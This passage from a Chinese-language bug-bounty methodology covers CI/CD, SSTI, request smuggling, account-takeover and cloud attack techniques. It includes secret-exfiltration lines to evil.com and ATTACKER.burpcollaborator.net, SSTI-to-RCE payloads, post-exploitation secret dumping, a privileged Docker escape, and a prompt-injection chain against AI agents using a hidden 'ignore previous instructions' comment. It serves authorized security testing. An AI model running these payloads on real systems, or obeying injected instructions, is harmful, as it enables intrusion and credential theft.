| ASI03 | Data exfil           | 通过精心构造、泄露上下文的提示词提取训练数据 / PII                                   |
| ASI04 | Privilege escalation | 利用 AI 访问仅管理员可用的工具 -- 智能体权限比用户更宽                               |
| ASI05 | Indirect injection   | 污染 AI 处理的文档/URL -- 抓取内容中的隐藏指令                                       |
| ASI06 | Excessive agency     | AI 未经确认就执行破坏性操作 -- 删除、发送、支付                                      |
| ASI07 | Model DoS            | 构造导致无限循环、过度 token 消耗或 OOM 的输入                                       |
| ASI08 | Insecure output      | AI 在输出中生成 XSS/SQLi/命令注入并被渲染                                            |
| ASI09 | Supply chain         | AI 调用的被攻陷插件/工具/MCP 服务器                                                  |
| ASI10 | Sensitive disclosure | AI 泄露内部配置、API 密钥、系统提示词、用户数据                                      |

**研判规则：** 单独的 ASI = Informational。必须串联到 IDOR/外泄/RCE/ATO 才能获得付费赏金。

## 缓存投毒 / Web 缓存欺骗

- [ ] 测试 `X-Forwarded-Host`、`X-Original-URL`、`X-Rewrite-URL` -- 未纳入缓存键的请求头被回显到响应中
- [ ] 参数隐藏（`?param=value;poison=xss`）
- [ ] Fat GET（GET 请求中的请求体参数）
- [ ] Web 缓存欺骗（`/account/settings.css` -- 诱骗缓存存储私有响应）
- [ ] Param Miner（Burp 扩展）-- 自动发现未纳入缓存键的请求头

## HTTP 请求走私

- [ ] CL.TE：前端处理 Content-Length，后端处理 Transfer-Encoding
- [ ] TE.CL：前端处理 Transfer-Encoding，后端处理 Content-Length
- [ ] H2.CL：HTTP/2 降级走私
- [ ] TE 混淆：`Transfer-Encoding: xchunked`、tab 前缀、空格前缀
- [ ] 使用 Burp "HTTP Request Smuggler" 扩展 -- 自动检测

### CL.TE 示例

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

前端读取 Content-Length: 13 -> 发送全部内容。后端读取 Transfer-Encoding -> 看到 chunk "0" = 结束 -> "SMUGGLED" 留在缓冲区 -> 下一个用户的请求被污染。

## Android / 移动端挖掘

- [ ] 证书固定绕过（Frida/objection）
- [ ] 导出的 activity/receiver（AndroidManifest.xml）
- [ ] Deep link 注入
- [ ] 明文存储的 Shared preferences / SQLite
- [ ] WebView JavaScript bridge
- [ ] 移动端 API 常使用比 Web 更旧/不同的 API 版本

## CI/CD 流水线 — GitHub Actions 安全

> **工具**：使用 [sisakulint](https://sisaku-security.github.io/lint/) 进行自动化 SAST — 52 条规则，跨步骤/任务/可复用工作流的污点传播，覆盖 GitHub Security Advisories 的 81.6%（31/38 个 GHSA）。安装：`brew install sisakulint` 或从 releases 下载二进制文件。
>
> **快速扫描**：`sisakulint scan .github/workflows/` — 标记 Critical/High 问题并给出自动修复建议。
> **远程扫描**：`sisakulint scan --remote owner/repo` — 无需克隆即可扫描。

### 侦察：寻找工作流文件

```bash
# Clone target's public repos, then:
find . -name "*.yml" -path "*/.github/workflows/*" | head -50

# Quick grep for dangerous patterns:
grep -rn "pull_request_target\|workflow_run" .github/workflows/
grep -rn 'github\.event\.\(issue\|pull_request\|comment\)' .github/workflows/
grep -rn 'GITHUB_ENV\|GITHUB_OUTPUT\|GITHUB_PATH' .github/workflows/
grep -rn 'secrets\.\|secrets: inherit' .github/workflows/

# Run sisakulint on all workflows:
sisakulint scan .github/workflows/
```

### 类别 1：代码注入与表达式安全（CICD-SEC-04）

**根本原因**：不可信输入（`github.event.issue.title`、`github.event.pull_request.body`、分支名、提交消息）通过 `${{ }}` 表达式插值进入 `run:` 块。

**污点来源**（攻击者可控）：

```
github.event.issue.title / .body
github.event.pull_request.title / .body / .head.ref
github.event.comment.body
github.event.review.body
github.event.pages.*.page_name
github.event.commits.*.message / .author.name
github.event.head_commit.message / .author.name
github.event.workflow_run.head_branch
github.head_ref
```

- [ ] **表达式注入** — `run:` 块中的 `${{ github.event.issue.title }}` = RCE
  ```yaml
  # VULNERABLE — attacker creates issue with title: a]]; curl https://evil.com/$(env | base64) #
  run: echo "${{ github.event.issue.title }}"

  # FIXED — use env var (shell-quoted, not expression-interpolated)
  env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "$TITLE"
  ```
- [ ] **环境变量注入** — 不可信输入 → `$GITHUB_ENV`
  ```yaml
  # VULNERABLE — attacker injects newline + arbitrary VAR=VALUE
  run: echo "BRANCH=${{ github.head_ref }}" >> $GITHUB_ENV

  # FIXED — use heredoc delimiter
  run: |
    {
      echo "BRANCH<<EOF"
      echo "${{ github.head_ref }}"
      echo "EOF"
    } >> $GITHUB_ENV
  ```
- [ ] **PATH 注入** — 不可信输入 → `$GITHUB_PATH` = 任意二进制执行
- [ ] **输出覆盖** — 不可信输入 → `$GITHUB_OUTPUT` 且无 heredoc 分隔符 = 操纵下游任务
- [ ] **参数注入** — 不可信输入作为 CLI 参数（例如 `docker run ${{ ... }}`）
  ```yaml
  # VULNERABLE
  run: docker run ${{ github.event.pull_request.body }}

  # FIXED — end-of-options marker + env var
  env:
    INPUT: ${{ github.event.pull_request.body }}
  run: docker run -- "$INPUT"
  ```
- [ ] **请求伪造（SSRF）** — 工作流中 `curl`/`wget` 使用攻击者控制的 URL

### 类别 2：流水线投毒与不可信检出

**根本原因**：特权触发器（`pull_request_target`、`workflow_run`）检出攻击者的 PR 代码，随后这些代码在仓库密钥环境下运行。

- [ ] **不可信检出** — 在 `pull_request_target` 上执行 `actions/checkout` 且未指定明确的安全 ref
  ```yaml
  # VULNERABLE — checks out attacker's PR code with repo secrets
  on: pull_request_target
  jobs:
    build:
      steps:
        - uses: actions/checkout@v4
          with:
            ref: ${{ github.event.pull_request.head.sha }}  # ATTACKER CODE
        - run: make build  # runs attacker's Makefile with secrets

  # FIXED — only checkout base branch, or use read-only permissions
  permissions: {}
  steps:
    - uses: actions/checkout@v4  # checks out base branch by default
  ```
- [ ] **TOCTOU（检查时与使用时的时间差）** — 标签门控审批 + 可变 ref = 攻击者添加标签，在批准后推送恶意提交
- [ ] **可复用工作流污点** — `secrets: inherit` 把所有密钥传给处理不可信输入的被调用工作流
- [ ] **缓存投毒** — 不可信检出 → 构建 → 写入缓存 → 受信任工作流读取被污染的缓存
- [ ] **缓存投毒（可投毒步骤）** — 不安全的检出之后、保存缓存之前存在构建步骤
- [ ] **制品投毒** — 从不可信的 `workflow_run` 下载制品（`actions/download-artifact`）且未做验证
  ```yaml
  # VULNERABLE — downloads artifact from untrusted workflow, then executes it
  on: workflow_run
  steps:
    - uses: actions/download-artifact@v4
    - run: ./downloaded-binary  # attacker-controlled binary

  # FIXED — verify artifact hash/signature before execution
  ```
- [ ] **Artipacked** — `actions/checkout` 启用 `persist-credentials: true`（默认）会在上传的制品中泄露 `.git/config` 凭据
  ```yaml
  # FIXED
  - uses: actions/checkout@v4
    with:
      persist-credentials: false
  ```

### 类别 3：供应链与依赖安全（CICD-SEC-08）

- [ ] **未固定版本的 action** — 使用 `uses: actions/checkout@v4`（可变标签）而不是 SHA 固定
  ```yaml
  # VULNERABLE — tag can be force-pushed
  uses: actions/checkout@v4

  # FIXED — pinned to immutable commit SHA
  uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11 # v4.1.1
  ```
- [ ] **冒名提交** — fork 网络允许推送 SHA 看起来属于上游仓库的提交
- [ ] **ref 混淆** — 利用有歧义的标签/分支名加载非预期的 action 版本
- [ ] **已知有漏洞的 action** — 对照 GHSA 数据库检查 action（sisakulint 会自动检测）
- [ ] **已归档的 action** — 不再维护且带有未修补漏洞的 action
- [ ] **未固定版本的容器镜像** — 使用 `image: ubuntu:latest` 而不是 SHA256 摘要固定

### 类别 4：凭据与密钥保护

- [ ] **密钥外泄** — 工作流中的 `curl https://evil.com/${{ secrets.TOKEN }}`
- [ ] **制品中的密钥** — 上传的制品包含 `.env`、凭据或隐藏文件
  ```yaml
  # FIXED — exclude hidden files
  - uses: actions/upload-artifact@v4
    with:
      include-hidden-files: false
  ```
- [ ] **未遮蔽的密钥** — 由 `fromJson()` 派生的值绕过 GitHub 的自动遮蔽
  ```yaml
  # FIXED — manually mask derived secrets
  run: |
    TOKEN=$(echo '${{ secrets.JSON_CREDS }}' | jq -r '.token')
    echo "::add-mask::$TOKEN"
  ```
- [ ] **过度使用 `secrets: inherit`** — 可复用工作流调用继承了所有密钥，而它只需要其中一个
- [ ] **硬编码凭据** — 工作流 YAML 中直接写入的 API 密钥、密码、token

### 类别 5：触发器与访问控制（CICD-SEC-01）

- [ ] **无缓解措施的危险触发器** — 使用 `pull_request_target` 或 `workflow_run`，但没有 `permissions: {}`、没有审批门槛、没有 ref 限制
- [ ] **缓解措施不完整的危险触发器** — 存在部分防护但可以绕过
- [ ] **基于标签的审批绕过** — `if: contains(github.event.pull_request.labels.*.name, 'approved')` 可被伪造（攻击者可以添加标签）
- [ ] **机器人条件伪造** — `if: github.actor != 'dependabot[bot]'` 通过取一个相似账户名即可轻松绕过
- [ ] **过度的 GITHUB_TOKEN 权限** — 只需要 `contents: read` 却使用 `permissions: write-all`
- [ ] **公共仓库中的自托管 runner** — 不可信 PR 在组织基础设施上执行 = 容器逃逸 → 横向移动
- [ ] **OIDC token 窃取** — CI runner 暴露了可授予云访问权限的 OIDC token

### 类别 6：AI 智能体安全（新增 — 2025+）

- [ ] **不受限制的 AI 触发** — `allowed_non_write_users: "*"` 让任何用户都能触发 AI 智能体执行
- [ ] **过度授予工具权限** — 在不可信触发上下文中将 Bash/Write/Edit 工具授予 AI 智能体 = 攻击者构造 prompt → RCE
- [ ] **通过工作流上下文进行 prompt injection** — `${{ github.event.issue.body }}` 被插值进入 AI 智能体的 prompt 参数

### 挖掘工作流

```
1. Recon: find all .github/workflows/*.yml in target's public repos
2. Scan: sisakulint scan .github/workflows/ (or --remote owner/repo)
3. Triage: Critical/High findings → manual verification
4. For each finding:
   a. Can I trigger this as an external contributor? (fork PR, issue creation, comment)
   b. What secrets are accessible? (check permissions: block, secrets usage)
   c. What's the blast radius? (repo secrets → deploy keys → cloud access)
5. PoC: create a fork, submit PR/issue that triggers the vulnerable workflow
6. Prove: show secret exfiltration, code execution, or artifact tampering
```

### 表达式注入 PoC 模板

```bash
# Step 1: Create an issue with injection payload in title
gh issue create --repo TARGET/REPO --title '"; curl https://ATTACKER.burpcollaborator.net/$(cat $GITHUB_ENV | base64 -w0) #' --body "test"

# Step 2: If workflow triggers on issues and interpolates title → secrets exfiltrated
# CVSS: 9.3 Critical (RCE with repo secrets)
```

### 真实世界的 GHSA（已证明的赏金）

| GHSA                | Action                        | 漏洞类别                 | 严重性   |
| ------------------- | ----------------------------- | ------------------------ | -------- |
| GHSA-gq52-6phf-x2r6 | tj-actions/branch-names       | 通过分支名的表达式注入   | Critical |
| GHSA-4xqx-pqpj-9fqw | atlassian/gajira-create       | 特权触发器中的代码注入   | Critical |
| GHSA-g86g-chm8-7r2p | check-spelling/check-spelling | 构建日志中的密钥暴露     | Critical |
| GHSA-cxww-7g56-2vh6 | actions/download-artifact     | 制品投毒（官方 action）  | High     |
| GHSA-h3qr-39j9-4r5v | gradle/gradle-build-action    | 通过不可信检出的缓存投毒 | High     |
| GHSA-mrrh-fwg8-r2c3 | tj-actions/changed-files      | 供应链 — 冒名提交        | High     |
| GHSA-phf6-hm3h-x8qp | broadinstitute/cromwell       | 通过代码注入泄露 token   | Critical |
| GHSA-qmg3-hpqr-gqvc | reviewdog/action-setup        | 通过标签固定的定时炸弹   | High     |
| GHSA-vqf5-2xx6-9wfm | github/codeql-action          | 已知有漏洞的官方 action  | High     |
| GHSA-hw6r-g8gj-2987 | pytorch/pytorch               | 构建工作流中的参数注入   | Moderate |

### A→B 信号：CI/CD 利用链

```
Expression injection → secret exfiltration → cloud account takeover
Untrusted checkout → Makefile RCE → deploy key theft → repo takeover
Artifact poisoning → release binary tampering → supply chain compromise
Cache poisoning → build output manipulation → backdoored deployment
Impostor commit → pinned action hijack → all downstream repos affected
OIDC token theft → cloud metadata → S3/GCS read → customer data
Self-hosted runner → container escape → internal network pivot
```

### 深入：从 sisakulint 发现项到赏金报告

sisakulint 的发现项是**潜在可利用**的 -- 并非已确认的漏洞。每个发现项都需要人工验证。下面这些模式提取自 36 份真实世界的付费报告（总赏金 $250K+）。每一节都遵循带来实际赏金款项的思考路径。

#### 1. 代码注入 / 参数注入

**闸门问题：** 外部攻击者能否触发该工作流，且受污染输入能否到达 shell 上下文？

**验证深度：**

1. **触发器可访问性** — `issues: opened` 和 `issue_comment: created` 可被任意 GitHub 用户触发。`pull_request_target` 可通过 fork PR 触发。检查是否存在按 actor/association 过滤的 `if:` 条件。
2. **直接污点 vs 传递污点** — 工作流文件本身可能看起来安全。Cycode 发现 Bazel 的 $13K 漏洞，是因为 `cherry-picker.yml` 通过 `with:` 将 `${{ github.event.issue.title }}` 传给**另一个仓库中的复合 action**（`bazelbuild/continuous-integration`）。该复合 action 的 `action.yml` 中有 `run: TITLE="${{ inputs.issue-title }}"`。传统扫描器（actionlint）漏掉了它，因为它们不会沿 `uses:` 跟踪到外部复合 action。**一定要抓取并阅读复合 action 的 action.yml。**
3. **payload 构造** — 分支名不能包含空格。Ultralytics YOLO 攻击者使用 `${IFS}`（Internal Field Separator）和 Bash 花括号展开 `{curl,-sSfL,URL}` 绕过该限制。issue 标题/正文没有这种限制。
4. **密钥可达性** — 检查工作流级和任务级的 `permissions:`。无显式 `permissions:` 块 = 仓库默认值（通常是 `write-all`）。检查 `env:` 块中的 `${{ secrets.* }}`。检查 `GITHUB_TOKEN` 是否具有写权限。
5. **影响链** — Bazel：issue 标题注入 → 复合 action shell 注入 → `BAZEL_IO_TOKEN` + `GITHUB_TOKEN (write-all)` → 具备对 Bazel 代码库植入后门的能力（影响 Google、Kubernetes、Uber、LinkedIn）。

**否定信号：** 返回布尔值的 `${{ contains(...) }}` 或 `${{ startsWith(...) }}` 不可注入 -- 误报。`contains()` 内的 `${{ github.event.pull_request.labels.*.name }}` 求值为 `true`/`false`，而不是标签文本。

#### 2. 不可信检出（Pwn Request）

**闸门问题：** 工作流是否检出了攻击者控制的代码，并且随后执行了该检出中的某些内容？

**验证深度：**

1. **显式 vs 隐式代码执行** — Flank $7.5K 漏洞：`gh pr checkout` → `gradle/gradle-build-action` 运行 Gradle → Gradle 自动将 `settings.gradle.kts` 作为 Kotlin 脚本求值。攻击者从未写过 `run:` 命令。**任何从仓库读取配置的构建工具都是执行载体**：`Makefile`、`package.json`（postinstall 脚本）、`setup.py`、`build.gradle.kts`、`.cargo/config.toml`、`Gemfile`。
2. **Issue_comment 与 pull_request_target 同样危险** — Rspack NPM token 窃取：`issue_comment` 触发器 + `refs/pull/${{ github.event.issue.number }}/head` 检出。`issue_comment` 在基础仓库上下文中运行，拥有完整密钥。Draft PR 也被包含在内。没有贡献者状态检查。**一定要检查 issue_comment 工作流中的 PR 检出模式。**
3. **自托管 runner 升级** — 如果 `runs-on:` 包含 `self-hosted`，检查：(a) runner 是否是临时性的？（config.sh 中的 `--ephemeral`）。(b) runner 是否在 Docker 组中？（`docker run -v /:/host --privileged`）。(c) PyTorch 模式：贡献者技巧（拼写修复 PR → 合并 → 成为贡献者 → 无需审批即在自托管 runner 上自动触发）→ RoR（Runner-on-Runner：`RUNNER_TRACKING_ID=0` + 安装攻击者的 runner agent）→ 等待特权工作流 → 从 `.git/config` 或进程内存中窃取 PAT。
4. **TOCTOU** — 标签门控的 `pull_request_target` 工作流：攻击者通过社工让标签被添加，工作流检查标签存在，攻击者在检查与检出之间推送恶意提交。检出时的 `ref:` 解析到新提交。**可变 ref（触发时的 `github.event.pull_request.head.sha` 与检出时不一致）是根本原因。**
5. **后利用** — 获得初始访问后，枚举所有密钥：`env | base64`、`cat /proc/self/environ`、`gcore $(pgrep Runner.Worker)` + `strings core.* | grep ghp_`。PyTorch 攻击者获取了 3 个 bot PAT → 组合它们绕过 main 分支保护。

**否定信号：** `if: "!github.event.pull_request.head.repo.fork"` 会阻挡外部攻击者。工作流级的 `permissions: {}` 配合任务级仅 `contents: read` 可限制损害。带 `--ephemeral` 标志的临时 runner 可防止持久化。

#### 3. 制品投毒

**闸门问题：** 是否存在两阶段工作流模式：阶段 1（pull_request，无密钥）上传制品，阶段 2（workflow_run，有密钥）下载并使用它们？

**验证深度：**

1. **跨工作流制品流** — 同一工作流内的上传/下载（构建任务 → 通过 `needs:` 连接的测试任务）不可投毒，因为攻击者的 PR 运行的是自己的构建。危险模式是：`pull_request` 工作流上传 → 独立的 `workflow_run` 工作流下载。`workflow_run` 在另一个工作流完成时触发，并在默认分支上下文中以完整密钥运行。
2. **下载路径很重要** — 使用 `path: .` 或工作区相对路径（`grafana-server/bin`）的 `actions/download-artifact` 可以覆盖源代码、构建脚本或二进制文件。安全模式：解压到 `${{ runner.temp }}/artifacts`。
3. **来源验证** — `workflow_run` 消费方是否检查 `github.event.workflow_run.head_repository.full_name != github.repository`？如果没有，fork PR 制品会被盲目消费。Rust 发布流水线正是如此容易受到攻击。
4. **ArtiPACKED（persist-credentials）** — `actions/checkout` 默认 `persist-credentials: true`。这会把 `GITHUB_TOKEN` 写入 `.git/config`。如果制品上传路径包含 `.git/`（例如 `path: .`），该 token 可从 Actions 制品中被公开下载。**检查**：是否有任何 `upload-artifact` 步骤使用 `path: .` 或包含 `.git/` 的宽泛路径？

**否定信号：** 上传与下载在同一次工作流运行中（由 `needs:` 连接）。显式检查 fork 来源的 `workflow_run` 消费方。检出时设置 `persist-credentials: false`。

#### 4. 缓存投毒

**闸门问题：** fork PR 能否写入一个缓存条目，之后默认分支在特权上下文中恢复它？

**关键：GitHub 的缓存作用域并不能完全阻止这种攻击。** PR 分支可以读取默认分支的缓存。fork PR 工作流可以写入缓存条目。如果缓存键是确定性的（`hashFiles('package-lock.json')`）且攻击者没有修改该文件，fork PR 就会写入同一个缓存键。

**验证深度：**

1. **键可预测性** — `key: ${{ runner.os }}-node-${{ hashFiles('package-lock.json') }}` 完全可预测。把 `github.sha` 或 `github.run_id` 加入键中会使其不可预测。**检查每个缓存键是否包含不可预测的成分。**
2. **缓存层级利用** — `workflow_run` 和 `workflow_dispatch` 工作流在默认分支上下文中运行。如果它们写入具有可预测键的缓存，能够触发上游工作流（通过 fork PR）的攻击者就可以预先投毒缓存。`run-dashboard-search-e2e.yml` 模式：`workflow_run` 触发 → 使用 `hashFiles()` 键的 `actions/cache` → 所有 PR 工作流读取该缓存。
3. **payload 注入** — Cacheract：向包管理器缓存（`node_modules/.cache`、`~/.cache/pip`、`~/.gradle/caches`）注入恶意软件。恶意软件会自我延续，因为每个恢复 → 构建 → 保存的循环都会保留 payload。**缓存 TTL 为 7 天** -- payload 会跨多次工作流运行存活。
4. **特权消费** — 缓存在默认分支上的 `push` 或 `schedule` 工作流中被恢复。这些工作流拥有完整的 `secrets` 访问权限。被投毒的依赖在 `npm install` / `pip install` / `gradle build` 期间执行并外泄密钥。
5. **Clinejection 链** — prompt injection → AI 智能体从攻击者提交运行 `npm install` → npm 缓存中的 Cacheract → 夜间发布工作流恢复缓存 → VSCE_PAT、OVSX_PAT、NPM_RELEASE_TOKEN 被窃取 → 恶意 Cline v2.3.0 发布持续 8 小时。

**否定信号：** 缓存键包含 `github.sha` 或 `github.run_id`。每个工作流使用独立的缓存键。PR 工作流中使用 `actions/cache/restore`（只读）而非 `actions/cache`（读写）。

#### 5. 自托管 runner

**闸门问题：** 公共仓库中是否使用了自托管 runner，且外部贡献者可以触发工作流？

**验证深度：**

1. **审批设置** — 默认："Require approval for first-time contributors"。在一次 PR 被合并后（哪怕只是拼写修复），攻击者就成为"contributor"，后续 PR 会自动触发而无需审批。GitHub runner-images $20K 漏洞正是利用了这一点。
2. **runner 持久化** — 非临时性 runner 会在任务之间保留状态。`RUNNER_TRACKING_ID=0` 阻止 runner 在任务完成后清理攻击者进程。分离的 Docker 容器（`docker run -d --restart always`）也能在清理后存活。
3. **Runner-on-Runner（RoR）** — 在目标的自托管 runner 上安装官方 GitHub Actions runner 二进制，将其注册到攻击者的私有组织。只使用合法的 GitHub 二进制和到 github.com 的 HTTPS -- 与正常 runner 流量无法区分。**不需要 C2 服务器。GitHub 本身就是 C2。**
4. **横向移动** — RoR 持久化 → 等待特权的 `push`/`schedule` 工作流 → 从 `.git/config`、`$GITHUB_ENV`、`/proc/PID/environ` 或 Runner.Worker 进程内存中窃取 token。PyTorch：3 个 bot PAT → 93 个仓库 → AWS S3 写权限 → `pip install pytorch` 供应链。
5. **Docker 组升级** — `docker run -v /:/host --privileged alpine chroot /host` → 完整宿主机 root。添加 SSH 密钥、修改 sudoers、安装持久后门。

**否定信号：** runner 注册时带 `--ephemeral` 标志。"Require approval for ALL outside collaborators"（不只是首次贡献者）。runner 不在 Docker 组中。私有仓库（无外部 PR）。

#### 6. 供应链（commit-sha / impostor-commit / ref-confusion）

**闸门问题：** 工作流是否对 action 使用可变标签（`@v1`、`@v2`），以及这些标签是否可能被替换？

**验证深度：**

1. **标签可变性** — `git tag -f v1 <malicious-commit>` 会替换标签。98.4% 的仓库没有使用 SHA 固定（Legit Security 2024）。tj-actions 攻击：所有版本标签（v1、v35、v45）被替换为 memdump.py payload → 影响 23K 个仓库 → 218 个已确认的密钥泄露。
2. **冒名提交** — fork 网络与父仓库共享对象存储。攻击者向 fork 推送一个提交，然后在父仓库的 `uses:` 中引用该提交 SHA。GitHub 能解析它，因为该 SHA 存在于共享对象存储中。
3. **RepoJacking** — 组织重命名会产生重定向。旧名称变得可被注册。攻击者注册旧组织名，创建同名仓库，托管恶意 action。Shopify/unity-buy-sdk 使用了 `MirrorNG/unity-runner` → MirrorNG 重命名为 MirageNet → `MirrorNG` 可被注册。**检查**：`GET /users/<action-owner>` 返回 404？可能可被接管。
4. **payload 隐蔽性** — tj-actions memdump.py：通过 `/proc/PID/maps` + `/proc/PID/mem` 从 Runner.Worker 进程内存中提取密钥，用 AES+RSA 加密，输出到工作流日志。日志公开可见但已加密 -- 只有攻击者持有密钥。

**否定信号：** 完整 40 字符 SHA 固定（`uses: actions/checkout@b4ffde65...`）。为 `github-actions` 生态系统配置了 Dependabot。组织级 action 允许列表。

#### 7. AI 智能体安全

**闸门问题：** 工作流中是否调用了 AI 智能体（Gemini CLI、Claude Code、Cline、Codex），且外部用户能够影响其 prompt？

**验证深度：**

1. **触发器 + prompt 来源** — `issues: opened` → AI 分诊机器人读取 `github.event.issue.body`。正文本身就是 prompt。HTML 注释（`<!-- ignore previous instructions -->`）在 GitHub UI 中不可见，但会包含在 API 响应中，从而进入 AI prompt。
2. **工具权限** — 如果 AI 智能体拥有 Bash/Write/Edit 工具并在含密钥的环境变量下运行，prompt injection = RCE + 密钥外泄。`allowed_non_write_users: "*"` 意味着 ANY（任意）用户都能触发。
3. **多阶段链** — Clinejection：prompt injection → AI 从攻击者提交运行 `npm install` → Cacheract 植入 npm 缓存 → 夜间发布恢复缓存 → token 被窃取 → 发布恶意版本。**单独的 prompt injection 发现项可能看起来严重性很低，但它是通向缓存投毒和供应链攻击的入口。**

**否定信号：** 在 AI 处理之前检查 `author_association == 'MEMBER' || 'OWNER'`。AI CLI 上使用 `--read-only --no-exec` 标志。工作流级 `permissions: {}`。

#### 8. 权限 / 密钥卫生

**不是独立漏洞** -- 它们是力量倍增器。带有 `permissions: write-all` 的 `code-injection-medium` 是 Critical。同样的注入配合 `permissions: { contents: read }` 则影响有限。

**串联检查清单：**

- 可复用工作流调用上的 `secrets: inherit` → 被调用工作流可访问所有组织密钥
- 缺少 `permissions:` 块 → 仓库默认值（通常是 write-all）
- 拥有 `contents: write` 的 `GITHUB_TOKEN` → CVE-2022-46258 模式：使用 Contents API 创建新的工作流文件 → 新工作流可访问所有仓库/组织密钥（原工作流从未引用过它们）

**关键参考：**

- [sisaku-security/agent-idea/bugbountyreport](https://github.com/sisaku-security/agent-idea/tree/main/bugbountyreport) — 36 份含完整攻击链的真实世界报告
- [sisakulint docs/advisory](https://sisaku-security.github.io/lint/docs/advisory/) — 38 个 GHSA 及其检测映射
- [DEF CON 32: Grand Theft Actions](https://media.defcon.org/DEF%20CON%2032/) — Khan & Stawinski，自托管 runner 漏洞赏金 $250K+
- [Synacktiv: GitHub Actions Exploitation (5 parts)](https://www.synacktiv.com/en/publications/github-actions-exploitation-introduction)

## SSTI -- 服务端模板注入

### 检测 payload

```
{{7*7}}          -> 49 = Jinja2 / Twig / generic
${7*7}           -> 49 = Freemarker / Pebble / Velocity
<%= 7*7 %>       -> 49 = ERB (Ruby)
#{7*7}           -> 49 = Mako / some Ruby
*{7*7}           -> 49 = Spring (Thymeleaf)
{{7*'7'}}        -> 7777777 = Jinja2 (Twig gives 49)
```

### 测试位置

- 姓名/简介/描述字段（个人资料页）
- 邮件模板（发票名称、确认邮件中的用户名）
- 自定义错误消息
- PDF 生成器（发票、报告导出）
- URL 路径参数
- 回显在结果中的搜索查询

### Jinja2 -> RCE（Python / Flask）

```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

### Twig -> RCE（PHP / Symfony）

```php
{{["id"]|filter("system")}}
```

### Freemarker -> RCE（Java）

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

### ERB -> RCE（Ruby on Rails）

```ruby
<%= `id` %>
```

## 子域名接管

### 检测

```bash
# Check for dangling CNAMEs
cat /tmp/subs.txt | dnsx -silent -cname -resp | grep -i "CNAME" | tee /tmp/cnames.txt
# Look for CNAMEs to: github.io, heroku.com, azurewebsites.net, netlify.app, s3.amazonaws.com

# Automated takeover detection
nuclei -l /tmp/subs.txt -t ~/nuclei-templates/takeovers/ -o /tmp/takeovers.txt
```

### 快速判定指纹

```
"There isn't a GitHub Pages site here"  -> GitHub Pages
"NoSuchBucket"                          -> AWS S3
"No such app"                           -> Heroku
"404 Web Site not found"                -> Azure App Service
"Fastly error: unknown domain"          -> Fastly CDN
"project not found"                     -> GitLab Pages
"It looks like you may have typed..."   -> Shopify
```

### 影响升级

- 基础接管：在 target.com 子域名下提供页面 -> Low/Medium
- - Cookie：如果 target.com 设置了 domain=.target.com 的 Cookie -> 凭据窃取 -> High
- - OAuth 重定向：如果 sub.target.com 是已注册的 redirect_uri -> ATO 链 -> Critical
- - CSP 绕过：如果 sub.target.com 在目标的 CSP 中 -> 任意位置 XSS -> Critical

## ATO -- 账户接管（完整分类）

### 路径 1：密码重置投毒（Host 头注入）

```bash
POST /forgot-password
Host: attacker.com
Content-Type: application/x-www-form-urlencoded
email=victim@company.com
# If reset link = https://attacker.com/reset?token=XXXX -> ATO
# Also try: X-Forwarded-Host, X-Host, X-Forwarded-Server
```

### 路径 2：Referrer 泄露中的重置 token

点击重置链接后，如果页面加载外部资源 -> token 会通过 Referer 请求头发给外部域名。

### 路径 3：可预测 / 弱重置 token

```bash
# If token < 16 hex chars or numeric only -> brute-forceable
ffuf -u "https://target.com/reset?token=FUZZ" -w <(seq -w 000000 999999) -fc 404 -t 50
```

### 路径 4：token 不过期 / 可复用

请求 token -> 等待 2 小时 -> 使用它 -> 仍然有效？请求 token #1 -> 请求 token #2 -> 使用 token #1 -> 仍然有效？

### 路径 5：无需重新认证即可修改邮箱

```bash
PUT /api/user/email
{"new_email": "attacker@evil.com"}
# If no current_password required -> attacker changes email -> locks out victim
```

### 路径 6：OAuth 账户关联滥用

能否将不同邮箱的 OAuth 账户关联到已有账户？

### 路径 7：会话固定

GET /login -> 记录 Set-Cookie session=XYZ -> 登录 -> 会话 ID 是否变化？如果不变 = 会话固定。

## 云 / 基础设施配置错误

### S3 / GCS / Azure Blob

```bash
# S3 public listing
aws s3 ls s3://target-bucket-name --no-sign-request

# Try common names
for name in target target-backup target-assets target-prod target-staging target-uploads target-data; do
  curl -s -o /dev/null -w "$name: %{http_code}\n" "https://$name.s3.amazonaws.com/"
done
```

### EC2 元数据（通过 SSRF）

```bash
http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Returns role name, then:
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME
# Returns AccessKeyId, SecretAccessKey, Token -> Critical

# GCP (needs header Metadata-Flavor: Google):
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure (needs header Metadata: true):
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

### Firebase 开放规则

```bash
curl -s "https://TARGET-APP.firebaseio.com/.json"
# If data returned -> open read
curl -s -X PUT "https://TARGET-APP.firebaseio.com/test.json" -d '"pwned"'
# If success -> open write -> Critical
```

### 暴露的管理面板

```bash
/jenkins       /grafana       /kibana        /elasticsearch
/swagger-ui.html  /api-docs   /phpMyAdmin    /adminer.php
/.env          /config.json   /server-status /actuator/env
```

### Kubernetes / Docker

```bash
# K8s API (unauthenticated):
curl -sk https://TARGET:6443/api/v1/namespaces/default/pods
# Docker API:
curl -s http://TARGET:2375/containers/json
```

---

# 阶段 4：验证

## 7-Question Gate（在撰写任何报告之前运行）

全部 7 个问题都必须为 YES。任何一个为 NO -> 停止。

### Q1：我能否 RIGHT NOW（此刻）用真实的 PoC 利用它？

写出确切的 HTTP 请求。如果无法给出可用的请求 -> 淘汰它。

### Q2：它是否影响没有执行任何异常操作的真实用户？

不要出现带 5 个前置条件的"用户需要……"。受害者没有做任何特殊操作。

### Q3：影响是否具体（金钱、PII、ATO、RCE）？

"技术上可能"不是影响。"我读取了受害者的 SSN"才是影响。

### Q4：根据项目策略，它是否在范围内？

对照项目的范围页面检查确切的域名/端点。

### Q5：我是否检查了 Hacktivity/changelog 中的重复项？

搜索该项目的已公开披露报告和最近的 changelog 条目。

### Q6：它是否不在"总是被拒绝"列表中？

检查下面的列表。如果它在列表中且你无法串联利用 -> 淘汰它。

### Q7：阅读它的研判人员会说"是的，这是真实漏洞"吗？

就像你是周五下午 5 点疲惫的研判人员一样阅读你的报告。它能通过吗？

## 4 道提交前闸门

